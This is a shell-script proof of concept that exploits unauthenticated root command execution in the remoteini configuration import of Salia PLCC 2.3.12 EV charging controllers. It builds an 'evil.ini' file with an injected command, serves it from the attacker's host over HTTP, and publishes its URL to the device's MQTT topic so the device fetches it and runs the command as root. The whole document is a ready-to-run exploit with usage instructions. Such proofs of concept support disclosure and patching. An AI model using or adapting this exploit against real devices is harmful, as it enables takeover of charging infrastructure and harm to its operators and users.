#!/bin/sh
# Unauthenticated root command execution via the remoteini configuration import
# on Salia PLCC 2.3.12.
#
# Usage: ./poc.sh <device-host> <attacker-host> [port]
#   <device-host>   IP/host of the charging controller (MQTT 1883)
#   <attacker-host> IP/host of this machine, reachable from the device
#   [port]          HTTP port served locally (default 8001)

DEVICE="${1:?usage: $0 <device-host> <attacker-host> [port]}"
ATTACKER="${2:?usage: $0 <device-host> <attacker-host> [port]}"
PORT="${3:-8001}"

cat > evil.ini <<'EOF'
ifup:br0; id > /tmp/usb_rce.txt; :
EOF

echo "Serving evil.ini on 0.0.0.0:$PORT"
python3 -m http.server "$PORT" >/tmp/poc_http.log 2>&1 &
HTTP_PID=$!
sleep 1

echo "Publishing port0/salia/remoteini to $DEVICE"
mosquitto_pub -h "$DEVICE" -p 1883 \
  -t 'port0/salia/remoteini' \
  -m "http://$ATTACKER:$PORT/evil.ini"

sleep 5
kill "$HTTP_PID" 2>/dev/null
echo "Check the device: cat /tmp/usb_rce.txt (expected: uid=0(root) gid=0(root) groups=0(root))"
